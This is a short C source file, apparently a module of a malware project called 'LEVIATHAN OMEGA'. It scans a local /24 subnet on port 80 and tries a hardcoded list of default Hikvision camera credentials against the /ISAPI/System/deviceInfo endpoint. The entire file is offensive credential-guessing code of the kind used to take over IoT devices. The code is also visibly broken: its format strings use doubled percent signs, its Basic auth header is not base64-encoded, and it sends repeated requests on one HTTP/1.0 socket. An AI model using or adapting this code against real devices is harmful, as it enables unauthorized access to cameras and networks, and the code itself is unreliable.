// LEVIATHAN OMEGA - devourer/dv_hikvision.c 
#include "../include/leviathan.h" 
 
void dv_hikvision(void) { 
    const char *creds[][2] = {{"admin","admin12345"},{"admin","admin"},{"admin","12345"},{"admin","hik12345"},{0,0}}; 
    for (int i = 1; i < 255; i++) { 
        char ip[16]; snprintf(ip, 16, "192.168.1.%%d", i); 
        SOCKET s = socket(AF_INET, SOCK_STREAM, 0); 
        struct sockaddr_in a = {AF_INET, htons(80)}; a.sin_addr.s_addr = inet_addr(ip); 
        struct timeval tv = {0,500000}; setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (char*)&tv, sizeof(tv)); 
        if (connect(s, (struct sockaddr*)&a, sizeof(a)) == 0) { 
            for (int c = 0; creds[c][0]; c++) { 
                char auth[512]; snprintf(auth, 512, "GET /ISAPI/System/deviceInfo HTTP/1.0\r\nAuthorization: Basic %%s:%%s\r\n\r\n", creds[c][0], creds[c][1]); 
                send(s, auth, (int)strlen(auth), 0); 
            } 
        } 
        closesocket(s); 
    } 
} 
